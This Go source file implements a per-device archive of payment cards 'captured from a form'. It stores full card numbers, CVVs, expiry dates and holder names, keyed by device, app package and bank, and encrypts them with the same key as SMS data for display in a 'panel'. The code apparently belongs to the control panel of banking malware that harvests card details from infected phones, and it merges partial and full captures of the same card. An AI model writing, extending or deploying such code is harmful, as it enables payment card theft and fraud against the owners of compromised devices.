package main

import (
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"sync"
)

const maxCardsPerDevice = 50

// CardRecord is one card captured from a form. PAN is stored only in the
// encrypted archive; the panel receives a masked number plus the full PAN for
// on-demand reveal/copy.
type CardRecord struct {
	At      string `json:"at"`
	RxAt    string `json:"rx_at,omitempty"`
	Pkg     string `json:"pkg,omitempty"`
	Bank    string `json:"bank,omitempty"`
	Pan     string `json:"pan,omitempty"`
	Masked  string `json:"masked"`
	Last4   string `json:"last4"`
	Brand   string `json:"brand,omitempty"`
	Expiry  string `json:"expiry,omitempty"`
	Cvv     string `json:"cvv,omitempty"`
	Holder  string `json:"holder,omitempty"`
	Partial bool   `json:"partial,omitempty"`
	Hash    string `json:"hash"`
	Origin  string `json:"origin,omitempty"`
}

// CardArchive keeps card captures per device in data/cards_<uid>.json,
// AES-256-GCM encrypted with the same installation key as SMS and AAD
// "cards:<uid>".
type CardArchive struct {
	mu    sync.Mutex
	cache map[string][]CardRecord
}

func NewCardArchive() *CardArchive {
	return &CardArchive{cache: make(map[string][]CardRecord)}
}

func cardsFile(uid string) string {
	return filepath.Join("data", "cards_"+uid+".json")
}

func cardsAAD(uid string) string { return "cards:" + uid }

// Upsert inserts or completes a card, deduped by hash (or last4 for masked
// captures). Newest first, capped.
func (a *CardArchive) Upsert(uid string, rec CardRecord) {
	if rec.Hash == "" {
		if rec.Last4 != "" {
			rec.Hash = "l4:" + rec.Pkg + ":" + rec.Last4
		} else {
			return
		}
	}
	a.mu.Lock()
	defer a.mu.Unlock()
	recs := a.loadLocked(uid)
	merged := false
	idx := -1
	for i := range recs {
		if recs[i].Hash == rec.Hash {
			idx = i
			break
		}
	}
	promoted := false
	if idx < 0 && rec.Pan != "" {
		// A masked capture (BIN+last4) is promoted when the full PAN arrives.
		for i := range recs {
			if recs[i].Partial && recs[i].Pkg == rec.Pkg && recs[i].Last4 == rec.Last4 &&
				prefixDigitsMatches(recs[i].Masked, rec.Pan) {
				idx = i
				promoted = true
				break
			}
		}
	}
	if idx < 0 && rec.Pan == "" {
		// The masked event can arrive after the full one (async emitters):
		// merge it into the full record instead of adding a duplicate.
		for i := range recs {
			if !recs[i].Partial && recs[i].Pkg == rec.Pkg && recs[i].Last4 == rec.Last4 &&
				prefixDigitsMatches(rec.Masked, recs[i].Pan) {
				idx = i
				break
			}
		}
	}
	if idx >= 0 {
		if rec.Pan != "" || promoted {
			recs[idx].Hash = rec.Hash
		}
		if rec.Pan != "" {
			recs[idx].Pan = rec.Pan
			recs[idx].Masked = rec.Masked
			recs[idx].Last4 = rec.Last4
			recs[idx].Partial = false
		}
		if rec.Expiry != "" {
			recs[idx].Expiry = rec.Expiry
		}
		if rec.Cvv != "" {
			recs[idx].Cvv = rec.Cvv
		}
		if rec.Holder != "" {
			recs[idx].Holder = rec.Holder
		}
		if rec.Brand != "" {
			recs[idx].Brand = rec.Brand
		}
		recs[idx].At = rec.At
		merged = true
	}
	if !merged {
		recs = append([]CardRecord{rec}, recs...)
	}
	if len(recs) > maxCardsPerDevice {
		recs = recs[:maxCardsPerDevice]
	}
	a.cache[uid] = recs
	a.saveLocked(uid, recs)
}

// prefixDigitsMatches compares the digits visible before the mask with the
// full PAN, so a BIN-only capture is promoted instead of duplicated.
func prefixDigitsMatches(masked, pan string) bool {
	star := strings.IndexAny(masked, "*•·")
	if star < 0 {
		return true
	}
	prefix := digitsOnly(masked[:star])
	return prefix == "" || strings.HasPrefix(pan, prefix)
}

func (a *CardArchive) Load(uid string) []CardRecord {
	a.mu.Lock()
	defer a.mu.Unlock()
	recs := a.loadLocked(uid)
	if recs == nil {
		return []CardRecord{}
	}
	return append([]CardRecord(nil), recs...)
}

func (a *CardArchive) DeleteDevice(uid string) {
	a.mu.Lock()
	defer a.mu.Unlock()
	delete(a.cache, uid)
	_ = os.Remove(cardsFile(uid))
}

// loadLocked accepts the encrypted envelope and the legacy plaintext array.
func (a *CardArchive) loadLocked(uid string) []CardRecord {
	if recs, ok := a.cache[uid]; ok {
		return recs
	}
	data, err := os.ReadFile(cardsFile(uid))
	if err != nil {
		return nil
	}
	plain := data
	if len(data) > 0 && data[0] == '{' {
		key, kerr := loadSmsKey()
		if kerr != nil {
			return nil
		}
		dec, derr := decryptSms(key, cardsAAD(uid), data)
		if derr != nil {
			return nil
		}
		plain = dec
	}
	var recs []CardRecord
	if json.Unmarshal(plain, &recs) != nil {
		return nil
	}
	a.cache[uid] = recs
	return recs
}

func (a *CardArchive) saveLocked(uid string, recs []CardRecord) {
	plain, err := json.Marshal(recs)
	if err != nil {
		return
	}
	key, err := loadSmsKey()
	if err != nil {
		return
	}
	env, err := encryptSms(key, cardsAAD(uid), plain)
	if err != nil {
		return
	}
	path := cardsFile(uid)
	if err := os.MkdirAll(filepath.Dir(path), 0700); err != nil {
		return
	}
	tmp := path + ".tmp"
	if err := os.WriteFile(tmp, env, 0600); err != nil {
		return
	}
	_ = os.Rename(tmp, path)
}
